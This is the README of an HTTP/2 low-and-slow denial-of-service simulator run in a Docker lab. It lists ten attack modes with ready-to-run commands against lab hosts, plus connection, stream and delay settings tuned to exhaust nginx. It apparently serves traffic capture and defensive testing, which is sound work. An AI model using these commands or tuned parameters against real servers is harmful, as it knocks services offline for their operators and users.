# HTTP/2 Attack Simulator

Standalone Docker container for simulating HTTP/2 slow/low DoS attacks.

## Building the Container

```bash
cd attacker
docker build -t http2-attacker .
```

## Running the Attacker

### Basic Usage

```bash
# Run with default parameters (help)
docker run --rm http2-attacker

# Run a normal request
docker run --rm --network sim_net --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-localhost --port 444 --path /auth/login --mode normal --conns 1 --source_ip 172.21.0.100
```

### Using Helper Scripts

**PowerShell:**
```powershell
# Default: slow_body mode, POST method, api-localhost:444, /auth/login, 600 connections
.\docker-run.ps1

# Custom parameters: mode host port conns path method
.\docker-run.ps1 delayed_finish api-localhost 444 300 /auth/login POST
.\docker-run.ps1 slow_body api-localhost 444 600 /api/data GET
```

**Bash:**
```bash
# Default: slow_body mode, POST method, api-localhost:444, /auth/login, 600 connections
./docker-run.sh

# Custom parameters: mode host port conns path method
./docker-run.sh delayed_finish api-localhost 444 300 /auth/login POST
./docker-run.sh slow_body api-localhost 444 600 /api/data GET
```

### Connect to Existing Docker Network

To attack services running in docker-compose:

```bash
# Find the network name
docker network ls | grep attack_net

# Run attacker on the same network with fixed IP
docker run --rm \
  --network http2-slow-attack-lab_attack_net \
  --ip 172.22.0.100 \
  http2-attacker python /app/http2_client.py \
  --host nginx --port 443 \
  --mode slow_body \
  --conns 300 \
  --streams 1 \
  --source_ip 172.22.0.100
```

### Attack Modes

- `normal`: Single request (for testing)
- `slow_body`: Slow body transmission attack
- `idle_stream`: Idle stream attack
- `delayed_finish`: Delayed finish attack
- `slow_headers`: Slow HEADERS drip attack (CONTINUATION frames)
- `header_table_abuse`: HPACK header table abuse (high entropy headers)
- `zombie_streams`: Maximum concurrent stream starvation
- `window_starvation`: Flow control window starvation (no WINDOW_UPDATE)
- `tiny_window`: Tiny window oscillation (frequent small WINDOW_UPDATE)
- `mixed_low_slow`: Combined attack mixing multiple slow/low techniques

### Example Commands

**Slow Body Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-localhost --port 444 \
  --mode slow_body \
  --method POST \
  --path /auth/login \
  --conns 600 \
  --streams 1 \
  --delay 1.0 \
  --body_size 5242880 \
  --source_ip 172.21.0.100
```

**Delayed Finish Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-localhost --port 444 \
  --mode delayed_finish \
  --method POST \
  --path /auth/login \
  --conns 600 \
  --streams 1 \
  --source_ip 172.21.0.100
```

**Idle Stream Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode idle_stream \
  --method POST \
  --path /auth/login \
  --conns 240 \
  --streams 20 \
  --body_size 5242880 \
  --source_ip 172.21.0.100
```

**Slow Headers Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode slow_headers \
  --method POST \
  --path /auth/login \
  --conns 200 \
  --delay 2.0 \
  --source_ip 172.21.0.100
```

**Header Table Abuse:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode header_table_abuse \
  --method POST \
  --path /auth/login \
  --conns 150 \
  --streams 10 \
  --source_ip 172.21.0.100
```

**Zombie Streams Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode zombie_streams \
  --method POST \
  --path /auth/login \
  --conns 200 \
  --streams 50 \
  --body_size 10485760 \
  --source_ip 172.21.0.100
```

**Window Starvation Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode window_starvation \
  --method POST \
  --path /auth/login \
  --conns 200 \
  --source_ip 172.21.0.100
```

**Tiny Window Oscillation:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode tiny_window \
  --method POST \
  --path /auth/login \
  --conns 150 \
  --delay 0.1 \
  --source_ip 172.21.0.100
```

**Mixed Low-and-Slow Attack:**
```bash
docker run --rm \
  --network sim_net \
  --ip 172.21.0.100 \
  http2-attacker python /app/http2_client.py \
  --host api-proxy --port 443 \
  --mode mixed_low_slow \
  --method POST \
  --path /auth/login \
  --conns 200 \
  --streams 15 \
  --delay 1.0 \
  --body_size 5242880 \
  --chunk_size 512 \
  --source_ip 172.21.0.100
```

## Finding a Valid Source IP

The source IP must be in the `sim_net` network subnet. To find available IPs:

```powershell
# Check network configuration and used IPs
.\find-available-ip.ps1

# Or manually inspect
docker network inspect sim_net
```

The `sim_net` network uses subnet `172.21.0.0/24`, so valid IPs are `172.21.0.1` through `172.21.0.254` (excluding the gateway at `.1`).

**Recommended IPs:** Use `172.21.0.100` or higher to avoid conflicts with existing containers.

## Source IP for Pcap Analysis

All requests use the configured source IP (e.g., `172.21.0.100`), making it easy to filter in pcap files:

```bash
# Wireshark/tcpdump filter
ip.src == 172.21.0.100
```

## Parameters

**Helper Script Parameters (in order):**
1. `mode`: Attack mode (default: `slow_body`)
2. `host`: Target hostname (default: `api-localhost`)
3. `port`: Target port (default: `444`)
4. `conns`: Number of concurrent connections (default: `600`)
5. `path`: Request path (default: `/auth/login`)
6. `method`: HTTP method (default: `POST`)

**Additional http2_client.py Parameters:**
- `--streams`: Number of streams per connection (default: 1)
- `--source_ip`: Source IP to bind to (must match Docker container IP)
- `--delay`: Delay between chunks/operations (for slow_body, slow_headers, tiny_window, mixed_low_slow modes)
- `--body_size`: Request body size in bytes (default: 5MB)
- `--chunk_size`: Chunk size for slow transmission (default: 1024 bytes)

## Attack Mode Descriptions

### slow_body
Sends request body data in small chunks with delays between chunks. Server allocates buffers and waits for complete request. **Optimal against nginx:** 200-300 connections, 1-2 streams, 1-2s delay, 5-10MB body.

### idle_stream
Opens streams with HEADERS but never sends DATA frames. Server waits indefinitely for promised data. **Optimal against nginx:** 240 connections (for 250 limit), 15-20 streams per connection, 5MB body_size.

### delayed_finish
Sends almost entire request body quickly, then withholds final chunk. Server waits for completion. **Optimal against nginx:** 200-300 connections, 1 stream, 5MB body, 1KB chunk_size.

### slow_headers
Sends HEADERS frames but keeps streams in HEADERS state, never completing. **Optimal against nginx:** 150-200 connections, 2-5s delay.

### header_table_abuse
Sends many unique headers per stream, defeating HPACK compression and bloating header table. **Optimal against nginx:** 100-150 connections, 10-20 streams, triggers memory growth.

### zombie_streams
Opens maximum concurrent streams per connection without sending data. Exhausts stream limits. **Optimal against nginx:** 200 connections, 50-100 streams per connection (up to nginx's max_concurrent_streams limit).

### window_starvation
Sends requests but never sends WINDOW_UPDATE frames, blocking server's outbound responses. **Optimal against nginx:** 200-300 connections, causes response buffer growth.

### tiny_window
Reads server responses in minimal chunks (1-10 bytes), forcing frequent small WINDOW_UPDATE frames. **Optimal against nginx:** 150-200 connections, 0.1-0.5s delay, creates control plane overhead.

### mixed_low_slow
Combines multiple attack techniques: some streams use slow_body, some are zombies, some use delayed_finish. **Optimal against nginx:** 200 connections, 15 streams, 1s delay, harder to detect and mitigate.

## Optimal Nginx Configurations for Testing

To effectively test these attacks, configure nginx with realistic limits:

```nginx
http {
    # Connection limits
    limit_conn_zone $binary_remote_addr zone=conn_limit_per_ip:10m;
    limit_conn conn_limit_per_ip 250;  # 250 connections per IP
    
    # HTTP/2 settings
    http2_max_concurrent_streams 100;  # Max streams per connection
    http2_recv_timeout 60s;            # Timeout for receiving request
    http2_idle_timeout 300s;            # Idle connection timeout
    
    # Buffer sizes
    client_body_buffer_size 10M;        # Buffer for request body
    client_max_body_size 10M;           # Max request body size
    
    # Timeouts
    client_body_timeout 60s;            # Timeout for reading request body
    send_timeout 60s;                   # Timeout for sending response
    
    server {
        listen 443 ssl http2;
        server_name api-proxy;
        
        # Apply connection limits
        limit_conn conn_limit_per_ip 250;
        
        location / {
            proxy_pass http://backend;
            proxy_http_version 1.1;
        }
    }
}
```

### Recommended Attack Parameters Against Standard Nginx (250 connection limit):

| Attack Mode | Connections | Streams | Delay | Body Size | Notes |
|------------|-------------|---------|-------|-----------|-------|
| `slow_body` | 200-250 | 1-2 | 1-2s | 5-10MB | Saturate connection pool |
| `idle_stream` | 240 | 15-20 | N/A | 5MB | Max streams per connection |
| `delayed_finish` | 200-250 | 1 | N/A | 5MB | Hold connections open |
| `slow_headers` | 150-200 | 1 | 2-5s | N/A | HEADERS state exhaustion |
| `header_table_abuse` | 100-150 | 10-20 | N/A | N/A | Memory pressure |
| `zombie_streams` | 200 | 50-100 | N/A | 10MB | Stream limit exhaustion |
| `window_starvation` | 200-250 | 1 | N/A | N/A | Response buffer growth |
| `tiny_window` | 150-200 | 1 | 0.1-0.5s | N/A | Control plane overhead |
| `mixed_low_slow` | 200 | 15 | 1s | 5MB | Multi-vector attack |

